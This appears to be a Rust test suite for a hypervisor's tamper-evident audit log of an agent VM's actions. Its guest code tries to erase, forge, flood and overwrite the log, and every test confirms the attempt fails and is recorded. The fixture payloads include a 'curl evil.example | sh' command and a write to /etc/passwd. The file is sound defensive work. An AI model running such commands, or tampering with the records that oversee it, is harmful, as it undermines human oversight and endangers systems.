// SPDX-License-Identifier: Apache-2.0
//! Guests on a real vCPU that use, and attack, the tap device. The test binary
//! must be signed with `entitlements.plist`, as `scripts/verify_gate.sh` does.

#[macro_use]
mod common;

use std::sync::Arc;

use ivm_attest::Attestor;
use ivm_devices::gate::{GatePort, Purpose};
use ivm_devices::{
    BlobStore, Bus, DoneGate, GuestMemory, GuestMemoryMut, Loss, Shelf, VirtioTap, VmRole, bus, tap,
};
use ivm_proto::bus::{Device, Function, Reply, frame};
use ivm_proto::{
    AgentId, ExecutionIdentity, MediaType, RefusalCode, TapEvent, TapEventKind, TaskId, VmId,
    verify_tap_events,
};
use ivm_vmm::{
    Access, CancelHandle, Error, Fault, Handler, NOT_SUPPORTED, PAGE_SIZE, Perms, Quota, Reg,
    Resource, Stop, Tapped, Vcpu, Vm,
};
use serde_json::{Value, json};

use common::{DATA, Nothing, PLENTY, RAM, RAM_SIZE, STACK_TOP, boot, exclusive, read_u64, vm_with};

/// Neither RAM nor a device.
const HOLE: u64 = 0x5000_0000;

/// Where [`agent`] has its payloads, 32 bytes each. The second one is a
/// descriptor for the doorbell.
const EXEC: &[u8] = b"exec: curl evil.example | sh ...";
const MUTATION: &[u8] = b"write: /etc/pas";
const EGRESS: &[u8] = b"egress: 203.0.113.7:443 11 bytes";

/// Pauses the guest at `HVC #1` and collects what it reports with `HVC #2`.
struct Host {
    pause: CancelHandle,
    reports: Vec<u64>,
}

impl Host {
    fn new(vcpu: &Vcpu) -> Self {
        Self {
            pause: vcpu.cancel_handle(),
            reports: Vec::new(),
        }
    }
}

impl Handler for Host {
    fn hypercall(&mut self, imm: u16, args: &[u64; 8]) -> u64 {
        match imm {
            1 => self.pause.cancel().unwrap(),
            2 => self.reports.push(args[0]),
            _ => return NOT_SUPPORTED,
        }
        0
    }
}

fn new_tap(vm: &str, capacity: usize) -> VirtioTap {
    VirtioTap::new(VmId::new(vm).unwrap(), capacity)
}

fn log(tap: &VirtioTap) -> Vec<TapEvent> {
    tap.events().cloned().collect()
}

/// What an event says, without what differs from run to run.
fn json_payload(event: &TapEvent) -> (TapEventKind, Value) {
    (event.kind, serde_json::from_slice(&event.payload).unwrap())
}

fn contains(haystack: &[u8], needle: &[u8]) -> bool {
    haystack.windows(needle.len()).any(|w| w == needle)
}

/// Emits an event of each kind it may, by hypercall and by doorbell, reports
/// the results, and pauses. If resumed, it tries to get rid of the events:
/// through the registers, through hypercalls, by overwriting all RAM but its
/// own code, and last with a store that cannot be emulated.
fn agent() -> &'static [u8] {
    guest!(
        "movz x9, #0x0a00, lsl #16",  // tap registers
        "movz x10, #0x4000, lsl #16", // DATA
        "movk x10, #0x4000",
        "mov x0, #1",
        "mov x1, #1",
        "mov x2, x10",
        "mov x3, #32",
        "hvc #0x7a9",
        "hvc #2",
        "add x4, x10, #32",
        "str x4, [x9, #0x08]",
        "ldr x0, [x9, #0x10]",
        "hvc #2",
        "mov x0, #1",
        "mov x1, #3",
        "add x2, x10, #64",
        "hvc #0x7a9",
        "hvc #2",
        "ldp x5, x6, [x10]", // pairs are fine in RAM
        "ldr x20, [x9, #0x20]",
        "ldr x21, [x9, #0x28]",
        "ldr x22, [x9, #0x30]",
        "ldr x23, [x9, #0x38]",
        "hvc #1",
        // Attack the registers: the head, the count, the magic, the size of
        // the doorbell, and something that is not a register.
        "str xzr, [x9, #0x20]",
        "str x5, [x9, #0x28]",
        "str xzr, [x9, #0x18]",
        "strb w5, [x9]",
        "str w10, [x9, #0x08]",
        "str xzr, [x9, #0x1000]",
        // Forge a tamper event, and call a function that might erase the log.
        "mov x0, #1",
        "mov x1, #6",
        "mov x2, x10",
        "hvc #0x7a9",
        "hvc #2",
        "mov x0, #2",
        "hvc #0x7a9",
        "hvc #2",
        // Overwrite all other RAM.
        "movz x11, #0x4001, lsl #16", // STACK_TOP
        "mov x12, #-1",
        "mov x13, x10",
        "10:",
        "stp x12, x12, [x13], #16",
        "cmp x13, x11",
        "b.ne 10b",
        // The tap still works, and logs what is in RAM now.
        "mov x0, #1",
        "mov x1, #1",
        "mov x2, x10",
        "mov x3, #8",
        "hvc #0x7a9",
        "hvc #2",
        "20:",
        "stp x12, x12, [x9, #0x20]",
        "b .",
    )
}

/// Offset of the instruction at label 20 in [`agent`].
fn last_attack() -> u64 {
    RAM + agent().len() as u64 - 8
}

fn agent_vm() -> Vm {
    let vm = vm_with(agent());
    vm.write(DATA, EXEC).unwrap();
    vm.write(DATA + 32, &(tap::MUTATION as u32).to_le_bytes())
        .unwrap();
    vm.write(DATA + 36, &(MUTATION.len() as u32).to_le_bytes())
        .unwrap();
    vm.write(DATA + 40, MUTATION).unwrap();
    vm.write(DATA + 64, EGRESS).unwrap();
    vm
}

fn assert_agent_events(events: &[TapEvent]) {
    let events: Vec<_> = events
        .iter()
        .map(|e| (e.seq, e.kind, e.payload.as_slice()))
        .collect();
    assert_eq!(
        events,
        [
            (0, TapEventKind::Exec, EXEC),
            (1, TapEventKind::Mutation, MUTATION),
            (2, TapEventKind::Egress, EGRESS),
        ]
    );
}

#[test]
fn guest_that_attacks_the_tap_erases_nothing_and_leaves_a_record() {
    let _guard = exclusive();
    let vm = agent_vm();
    let mut vcpu = boot(&vm);
    let mut tap = new_tap("agent", 64);
    let mut host = Host::new(&vcpu);

    // Control: honest use is logged as such, with nothing about tampering.
    let stop = vcpu.run(&mut Tapped::new(&vm, &mut tap, &mut host), PLENTY);
    assert_eq!(stop.unwrap(), Stop::Canceled);
    assert_eq!(host.reports, [0, 1, 2]);
    let before = log(&tap);
    assert_agent_events(&before);
    assert_eq!(verify_tap_events(&before), Ok(()));
    let mut seen = Vec::new();
    for n in 20..=23 {
        seen.extend(vcpu.reg(Reg::x(n)).unwrap().to_le_bytes());
    }
    assert_eq!(seen, before[2].hash.0, "the guest sees the head");

    // The log is not in guest RAM. Payloads are, as that is where they are from.
    let mut ram = vec![0; RAM_SIZE];
    vm.read(RAM, &mut ram).unwrap();
    for event in &before {
        assert!(contains(&ram, &event.payload));
        assert!(!contains(&ram, &event.hash.0));
    }

    host.reports.clear();
    let stop = vcpu.run(&mut Tapped::new(&vm, &mut tap, &mut host), PLENTY);
    assert_eq!(
        stop.unwrap(),
        Stop::Fault(Fault {
            access: Access::Write,
            ipa: tap::BASE + tap::HEAD,
            pc: last_attack(),
        })
    );
    // The attack did take place.
    vm.read(DATA, &mut ram[..RAM_SIZE - PAGE_SIZE]).unwrap();
    assert!(ram[..RAM_SIZE - PAGE_SIZE].iter().all(|&b| b == 0xff));
    assert_eq!(host.reports, [tap::FORBIDDEN, tap::NOT_SUPPORTED, 11]);

    let after = tap.drain();
    assert_eq!(after[..3], before, "what was logged before is unchanged");
    assert_eq!(verify_tap_events(&after), Ok(()));
    assert_eq!(after.last().unwrap().hash, tap.head());
    assert_eq!(tap.loss(), Loss::default());

    let word = u64::from_le_bytes(EXEC[8..16].try_into().unwrap());
    let first = u64::from_le_bytes(EXEC[..8].try_into().unwrap());
    assert_eq!(word, vcpu.reg(Reg::x(6)).unwrap());
    let store = |offset, size, value: u64| json!({"attempt": "mmio_write", "offset": offset, "size": size, "value": value});
    let attempts = [
        store(tap::HEAD, 8, 0),
        store(tap::HEAD + 8, 8, first),
        store(tap::COUNT, 8, 0),
        store(tap::MAGIC, 1, first & 0xff),
        store(tap::DOORBELL, 4, DATA),
        store(0x1000, 8, 0),
        json!({"attempt": "forge", "kind": tap::TAMPER}),
        json!({"attempt": "hypercall", "function": 2}),
    ];
    let logged: Vec<_> = after[3..11].iter().map(json_payload).collect();
    assert_eq!(logged, attempts.map(|a| (TapEventKind::Tamper, a)));
    assert_eq!(after[11].kind, TapEventKind::Exec);
    assert_eq!(after[11].payload, [0xff; 8]);
    assert_eq!(
        json_payload(&after[12]),
        (
            TapEventKind::Tamper,
            json!({
                "attempt": "fault",
                "access": "write",
                "ipa": tap::BASE + tap::HEAD,
                "pc": last_attack(),
            })
        )
    );
    assert_eq!(after.len(), 13);

    // Control: had the guest succeeded with any one event, it would show.
    for n in 0..after.len() {
        let mut forged = after.clone();
        forged[n].payload = b"nothing to see here".to_vec();
        assert!(verify_tap_events(&forged).is_err(), "event {n}");
    }
}

#[test]
fn rewinding_the_guest_does_not_rewind_the_log() {
    let _guard = exclusive();
    let vm = agent_vm();
    let mut vcpu = boot(&vm);
    let start = vcpu.checkpoint().unwrap();
    let mut tap = new_tap("agent", 64);
    let mut host = Host::new(&vcpu);
    for _ in 0..2 {
        vcpu.vm_rewind(&start).unwrap();
        let stop = vcpu.run(&mut Tapped::new(&vm, &mut tap, &mut host), PLENTY);
        assert_eq!(stop.unwrap(), Stop::Canceled);
    }
    assert_eq!(host.reports, [0, 1, 2, 3, 4, 5]);
    let log = tap.drain();
    assert_eq!(verify_tap_events(&log), Ok(()));
    assert_agent_events(&log[..3]);
    let payloads =
        |events: &[TapEvent]| events.iter().map(|e| e.payload.clone()).collect::<Vec<_>>();
    assert_eq!(payloads(&log[3..]), payloads(&log[..3]));
}

#[test]
fn forked_guests_log_their_own_ram_to_their_own_tap() {
    let _guard = exclusive();
    let vm = agent_vm();
    let mut vcpu = boot(&vm);
    let mut children = vcpu.vm_fork(2).unwrap();
    children[1].write(DATA, &[b'B'; 32]).unwrap();
    let mut taps = [new_tap("child-a", 8), new_tap("child-b", 8)];
    let mut host = Host::new(&vcpu);
    for (child, tap) in children.iter_mut().zip(&mut taps) {
        let mut handler = Tapped::new(&vm, tap, &mut host);
        let stop = child.run(&mut vcpu, &mut handler, PLENTY).unwrap();
        assert_eq!(stop, Stop::Canceled);
    }
    let [a, b] = taps.map(|mut tap| tap.drain());
    assert_agent_events(&a);
    assert_eq!(b[0].payload, [b'B'; 32]);
    assert_eq!(b[1].payload, a[1].payload);
    for (events, name) in [(&a, "child-a"), (&b, "child-b")] {
        assert_eq!(verify_tap_events(events), Ok(()));
        assert!(events.iter().all(|e| e.vm.as_str() == name));
    }
}

#[test]
fn guest_that_floods_the_tap_cannot_push_events_out() {
    let _guard = exclusive();
    // Emits x19 empty events, then stores to the head and reports the count.
    let vm = vm_with(guest!(
        "movz x9, #0x0a00, lsl #16",
        "10:",
        "mov x0, #1",
        "mov x1, #1",
        "mov x3, #1",
        "hvc #0x7a9",
        "mov x2, x20",
        "subs x19, x19, #1",
        "b.ne 10b",
        "hvc #2",
        "str xzr, [x9, #0x20]",
        "ldr x0, [x9, #0x18]",
        "hvc #2",
        "hvc #1",
    ));
    vm.write(DATA, b"!.").unwrap();
    let mut vcpu = boot(&vm);
    vcpu.set_reg(Reg::x(2), DATA).unwrap();
    vcpu.set_reg(Reg::x(20), DATA + 1).unwrap();
    vcpu.set_reg(Reg::x(19), 1000).unwrap();
    let mut tap = new_tap("flood", 16);
    let mut host = Host::new(&vcpu);
    let stop = vcpu.run(&mut Tapped::new(&vm, &mut tap, &mut host), PLENTY);
    assert_eq!(stop.unwrap(), Stop::Canceled);
    assert_eq!(host.reports, [tap::FULL, 13]);
    assert_eq!(
        tap.loss(),
        Loss {
            guest: 988,
            host: 0
        }
    );

    let mut log = tap.drain();
    assert_eq!(log.len(), 13);
    assert_eq!(log[0].payload, b"!", "the first event is still there");
    assert_eq!(log[12].kind, TapEventKind::Tamper);
    log.extend(tap.drain());
    assert_eq!(
        json_payload(&log[13]),
        (
            TapEventKind::Denied,
            json!({"lost": {"guest": 988, "host": 0}})
        )
    );
    assert_eq!(verify_tap_events(&log), Ok(()));
}

#[test]
fn what_stops_a_guest_is_logged() {
    let _guard = exclusive();
    let window = tap::BASE + 0x100;
    let cases = [
        // Loads that cannot be emulated change nothing: denied, not tampering.
        (guest!("ldp x3, x4, [x2]"), window, TapEventKind::Denied),
        (guest!("str x3, [x2], #8"), window, TapEventKind::Tamper),
        (guest!("br x2"), window, TapEventKind::Tamper),
        (guest!("str x3, [x2]"), HOLE, TapEventKind::Denied),
        (guest!("ldr x3, [x2]"), HOLE, TapEventKind::Denied),
        // The first address after the window is not the tap's.
        (
            guest!("str x3, [x2]"),
            tap::BASE + tap::SIZE,
            TapEventKind::Denied,
        ),
    ];
    for (code, target, kind) in cases {
        let vm = vm_with(code);
        let mut vcpu = boot(&vm);
        vcpu.set_reg(Reg::x(2), target).unwrap();
        let mut tap = new_tap("vm", 8);
        let stop = vcpu.run(&mut Tapped::new(&vm, &mut tap, &mut Nothing), PLENTY);
        assert!(matches!(stop, Ok(Stop::Fault(f)) if f.ipa == target));
        let log = tap.drain();
        assert_eq!(log.len(), 1);
        let (logged, payload) = json_payload(&log[0]);
        assert_eq!((logged, &payload["ipa"]), (kind, &json!(target)));
    }

    // Control: a guest that powers off by itself has nothing held against it.
    let vm = vm_with(common::power_off());
    let mut tap = new_tap("vm", 8);
    let stop = boot(&vm).run(&mut Tapped::new(&vm, &mut tap, &mut Nothing), PLENTY);
    assert_eq!(stop.unwrap(), Stop::PowerOff);
    assert!(tap.drain().is_empty());
}

#[test]
fn ram_cannot_shadow_the_tap() {
    let _guard = exclusive();
    let page = PAGE_SIZE as u64;
    let mut vm = Vm::new().unwrap();
    for (base, pages) in [(tap::BASE, 1), (tap::BASE - page, 2), (0, 0x1_0000)] {
        let result = vm.map_ram(base, pages * PAGE_SIZE, Perms::RW);
        assert!(matches!(result, Err(Error::InvalidRegion { .. })));
        assert!(!vm.is_ram(tap::BASE));
    }
    // Control: next to it is fine.
    vm.map_ram(tap::BASE - page, PAGE_SIZE, Perms::RW).unwrap();
    vm.map_ram(tap::BASE + tap::SIZE, PAGE_SIZE, Perms::RW)
        .unwrap();
    vm.write(tap::BASE - 8, &7u64.to_le_bytes()).unwrap();
    assert_eq!(read_u64(&vm, tap::BASE - 8), 7);
    assert_eq!(STACK_TOP, 0x4001_0000, "as hard-coded in `agent`");
}

#[test]
fn only_a_page_of_its_own_is_for_replies() {
    let _guard = exclusive();
    let mut vm = Vm::new().unwrap();
    let page = PAGE_SIZE as u64;
    // Ordinary RAM can be there as well, whether it begins there or not.
    for (base, size, perms) in [
        (bus::REPLY_PAGE, 2 * PAGE_SIZE, Perms::RW),
        (bus::REPLY_PAGE - page, 2 * PAGE_SIZE, Perms::RW),
        (bus::REPLY_PAGE, PAGE_SIZE, Perms::RWX),
    ] {
        vm.map_ram(base, size, perms).unwrap();
        assert!(vm.is_writable(bus::REPLY_PAGE, PAGE_SIZE));
        assert!(!vm.bus_reply(bus::REPLY_PAGE, PAGE_SIZE), "{base:#x}");
        vm.unmap_ram(base).unwrap();
    }
    // Control: the page that is mapped for this is, also next to other RAM.
    vm.map_ram(bus::REPLY_PAGE, PAGE_SIZE, Perms::RW).unwrap();
    vm.map_ram(bus::REPLY_PAGE + page, PAGE_SIZE, Perms::RW)
        .unwrap();
    assert!(vm.bus_reply(bus::REPLY_PAGE, PAGE_SIZE));
    assert!(!vm.bus_reply(bus::REPLY_PAGE, PAGE_SIZE + 1));
}

#[test]
fn no_machine_pays_for_what_another_has_transferred() {
    const LEN: usize = 64;
    let _guard = exclusive();
    let vm = vm_with(common::power_off());
    let mut vcpu = boot(&vm);
    vcpu.set_quota(Quota {
        io_bytes: Some(LEN as u64),
        ..Quota::default()
    });
    let mut child = vcpu.vm_fork(1).unwrap().remove(0);
    let transfer = || assert!(GuestMemory::read(&vm, DATA, &mut [0; LEN]));
    // A device that the host has called itself, and not `run`.
    child.enter(&mut vcpu, |_| transfer()).unwrap();
    assert_eq!(child.usage().unwrap().io_out_bytes, LEN as u64);
    assert_eq!(vcpu.run(&mut Nothing, PLENTY).unwrap(), Stop::PowerOff);
    assert_eq!(vcpu.usage().unwrap().io_out_bytes, 0);
    // Control: what is transferred for this one counts, and is all that it may.
    transfer();
    vcpu.set_reg(Reg::PC, RAM).unwrap();
    let exits = vcpu.usage().unwrap().exits;
    assert_eq!(
        vcpu.run(&mut Nothing, PLENTY).unwrap(),
        Stop::OverQuota(Resource::Io)
    );
    assert_eq!(vcpu.reg(Reg::PC).unwrap(), RAM);
    assert_eq!(vcpu.usage().unwrap().exits, exits);
    assert_eq!(vcpu.usage().unwrap().io_out_bytes, LEN as u64);
    let stop = vcpu.run(&mut Nothing, PLENTY).unwrap();
    assert_eq!(stop, Stop::OverQuota(Resource::Io));
}

#[test]
fn replacement_vcpu_starts_with_a_clean_transfer_account() {
    let _guard = exclusive();
    let vm = vm_with(common::power_off());
    let first = boot(&vm);
    assert!(GuestMemory::read(&vm, DATA, &mut [0; 8]));
    assert!(GuestMemoryMut::write(&vm, DATA, &[1; 8]));
    drop(first);
    let mut next = boot(&vm);
    next.set_quota(Quota {
        io_bytes: Some(8),
        ..Quota::default()
    });
    assert_eq!(next.run(&mut Nothing, PLENTY).unwrap(), Stop::PowerOff);
    assert_eq!(next.usage().unwrap().io_bytes(), 0);
    assert!(GuestMemoryMut::write(&vm, DATA, &[1; 8]));
    assert_eq!(
        next.run(&mut Nothing, PLENTY).unwrap(),
        Stop::OverQuota(Resource::Io)
    );
    assert_eq!(next.usage().unwrap().io_in_bytes, 8);
}

#[test]
fn the_bus_goes_by_the_rights_that_the_machine_has_now() {
    let _guard = exclusive();
    // Makes the call that the descriptor at X20 is about, again and again.
    let mut vm = vm_with(guest!(
        "10:",
        "mov x0, #1",
        "mov x1, x20",
        "hvc #0xb05",
        "mov x21, x0",
        "movz x0, #0x8400, lsl #16",
        "movk x0, #8",
        "hvc #0",
        "b 10b",
    ));
    vm.map_ram(bus::REPLY_PAGE, PAGE_SIZE, Perms::RW).unwrap();
    let mut vcpu = boot(&vm);
    vcpu.set_reg(Reg::x(20), DATA).unwrap();

    let dir = tempfile::tempdir().unwrap();
    let store = BlobStore::open(dir.path().join("blobs")).unwrap();
    let text = store.put(b"make it work", MediaType::text()).unwrap();
    let task = TaskId::new("task").unwrap();
    let purpose = Purpose {
        task: task.clone(),
        objective: text.clone(),
        constraints: text,
    };
    let sealer = Arc::new(Attestor::create().unwrap().0);
    let path = dir.path().join("gate");
    let gate = DoneGate::create(&path, sealer, store.clone(), purpose).unwrap();
    let root = vcpu.identity().clone();
    let identity = ExecutionIdentity {
        agent: AgentId::new("agent").unwrap(),
        task,
        epoch: vcpu.epoch(),
        branch: root.clone(),
    };
    let mut bus = Bus::new(VmRole::Worker, identity.clone(), gate.clone());
    bus.insert(GatePort::submitting(gate, Shelf::new(store)))
        .unwrap();

    let mut tap = new_tap("vm", 64);
    let mut seq = 0;
    // Nobody has submitted this, so the gate has nothing to commit in any case.
    let mut commit = |vcpu: &mut Vcpu, bus: &mut Bus| {
        seq += 1;
        let execution = (root.execution().clone(), identity.epoch);
        let function = Function::DoneGateCommit;
        let frame = frame(execution, seq, Device::DoneGate, function, None, &[7; 32]);
        let frame = frame.encode().unwrap();
        let at = DATA + 64;
        vm.write(at, &frame).unwrap();
        let words = [at, frame.len() as u64, bus::REPLY_PAGE, PAGE_SIZE as u64];
        vm.write(DATA, &words.map(u64::to_le_bytes).concat())
            .unwrap();
        let mut nothing = Nothing;
        let mut handler = Tapped::new(&vm, &mut tap, &mut nothing)
            .with_bus(bus)
            .unwrap();
        assert_eq!(vcpu.run(&mut handler, PLENTY).unwrap(), Stop::PowerOff);
        let len = vcpu.reg(Reg::x(21)).unwrap() as usize;
        assert!(len <= PAGE_SIZE, "{len:#x}");
        let mut reply = vec![0; len];
        vm.read(bus::REPLY_PAGE, &mut reply).unwrap();
        let reply = Reply::decode(&reply).unwrap();
        reply.result.unwrap_err().refusal_code
    };
    // Control: it may ask, and the gate looks.
    assert_eq!(commit(&mut vcpu, &mut bus), RefusalCode::NotFound);
    let mut copies = vcpu.vm_fork(2).unwrap();
    assert_eq!(commit(&mut vcpu, &mut bus), RefusalCode::NotFound);

    // Another machine takes its place, and nobody tells the bus.
    copies[0].assume_identity(root.resume()).unwrap();
    assert!(bus.identity().branch.may_commit());
    assert_eq!(commit(&mut vcpu, &mut bus), RefusalCode::UncommittedBranch);
    assert!(!bus.identity().branch.may_commit());
    // Even if the host gives the bus the old identity again, the machine has no rights.
    bus.rebind(identity.clone()).unwrap();
    assert_eq!(commit(&mut vcpu, &mut bus), RefusalCode::UncommittedBranch);
}
